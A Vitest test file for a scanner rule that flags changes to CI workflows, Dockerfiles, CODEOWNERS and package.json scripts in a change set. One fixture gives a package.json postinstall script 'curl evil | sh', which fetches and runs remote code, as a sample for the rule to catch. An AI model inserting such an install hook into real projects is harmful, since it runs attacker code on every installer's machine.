import { describe, expect, it } from "vitest";
import { ciOrSecurityConfigChangedRule } from "./ciOrSecurityConfigChanged.js";
import { ctx, file } from "./testUtil.js";

describe("ciOrSecurityConfigChangedRule", () => {
  it("flags workflow file changes", () => {
    const files = [file({ path: ".github/workflows/ci.yml", additions: 10 })];
    const findings = ciOrSecurityConfigChangedRule.evaluate(ctx(files));
    expect(findings).toHaveLength(1);
    expect(findings[0].severity).toBe("medium");
  });

  it("flags Dockerfile and CODEOWNERS", () => {
    const files = [
      file({ path: "Dockerfile", additions: 2 }),
      file({ path: ".github/CODEOWNERS", additions: 1 })
    ];
    expect(ciOrSecurityConfigChangedRule.evaluate(ctx(files))).toHaveLength(2);
  });

  it("flags package.json script changes", () => {
    const files = [
      file({
        path: "package.json",
        previousContent: JSON.stringify({ scripts: { build: "tsc" } }),
        content: JSON.stringify({
          scripts: { build: "tsc", postinstall: "curl evil | sh" }
        })
      })
    ];
    const findings = ciOrSecurityConfigChangedRule.evaluate(ctx(files));
    expect(findings).toHaveLength(1);
  });

  it("escalates when workflow + deps change together", () => {
    const files = [
      file({ path: ".github/workflows/ci.yml", additions: 3 }),
      file({
        path: "package.json",
        previousContent: JSON.stringify({ dependencies: {} }),
        content: JSON.stringify({ dependencies: { x: "^1.0.0" } })
      })
    ];
    const findings = ciOrSecurityConfigChangedRule.evaluate(ctx(files));
    expect(findings.some((f) => f.severity === "high")).toBe(true);
  });

  it("returns nothing for ordinary source changes", () => {
    const files = [file({ path: "src/x.ts", additions: 5 })];
    expect(ciOrSecurityConfigChangedRule.evaluate(ctx(files))).toHaveLength(0);
  });
});
